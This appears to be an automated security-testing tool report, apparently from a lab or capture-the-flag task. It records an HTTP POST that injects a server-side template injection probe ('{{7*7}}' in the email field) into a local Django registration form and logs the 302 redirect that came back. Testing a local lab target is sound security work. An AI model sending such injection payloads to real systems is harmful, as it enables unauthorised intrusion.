# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-16
- **Identifier**: post_step2_email_ssti_payload
- **Call ID**: 3IxNNdZBKECNQBFZDTJGH2mcNWH

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: |-
    Cookie: sessionid=ycy75ibgif46thgivio4zuowz3fci68p; csrftoken=HemcTDesYNDGB7sBTIGGQJ5YtaLtNoea
    Referer: http://127.0.0.1:32831/accounts/register/step2/
https: auto
keyword: Location
method: POST
post-params: csrfmiddlewaretoken=lQUt8Rj8JecJyWS0savbleIICf5vGzA6SU6vRknqxRFfZTarbI1H1NDwVfGOjNE6&email={{7*7}}@ssti.local
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32831/accounts/register/step2/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32831/accounts/register/step2/)
[info] request packet (540 bytes):
POST /accounts/register/step2/ HTTP/1.1
Host: 127.0.0.1:32831
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: sessionid=ycy75ibgif46thgivio4zuowz3fci68p; csrftoken=HemcTDesYNDGB7sBTIGGQJ5YtaLtNoea
Referer: http://127.0.0.1:32831/accounts/register/step2/
Content-Type: application/x-www-form-urlencoded
Content-Length: 121

csrfmiddlewaretoken=lQUt8Rj8JecJyWS0savbleIICf5vGzA6SU6vRknqxRFfZTarbI1H1NDwVfGOjNE6&email=%7B%7B7%2A7%7D%7D%40ssti.local
[info] remote 127.0.0.1:32831 is open
[info] dns: 113ns, connect: 195.97µs, server: 9.566974ms, total: 10.293234ms
[info] response: HTTP/1.1 302 Found (body size: 0)
[info] response packet [size:479] saved to /home/djx/yakit-projects/temp/http-response-3422528968.txt
[info] response packet (479 bytes):
HTTP/1.1 302 Found
Date: Fri, 04 Dec 2026 13:43:41 GMT
Server: WSGIServer/0.2 CPython/3.9.2
Content-Type: text/html; charset=utf-8
Location: /accounts/register/step3/
X-Frame-Options: DENY
Vary: Cookie
X-Content-Type-Options: nosniff
Referrer-Policy: same-origin
Cross-Origin-Opener-Policy: same-origin
Set-Cookie:  sessionid=ycy75ibgif46thgivio4zuowz3fci68p; expires=Fri, 04 Dec 2026 13:43:41 GMT; HttpOnly; Max-Age=1209600; Path=/; SameSite=Lax
Content-Length: 0


[info] searching keyword pattern: Location
[info] keyword match:
   2 | Date: Fri, 04 Dec 2026 13:43:41 GMT
   3 | Server: WSGIServer/0.2 CPython/3.9.2
   4 | Content-Type: text/html; charset=utf-8
   5 > Location: /accounts/register/step3/
        ^~~~~~~~~                          
   6 | X-Frame-Options: DENY
   7 | Vary: Cookie
   8 | X-Content-Type-Options: nosniff

``````````

## STDERR

(empty)
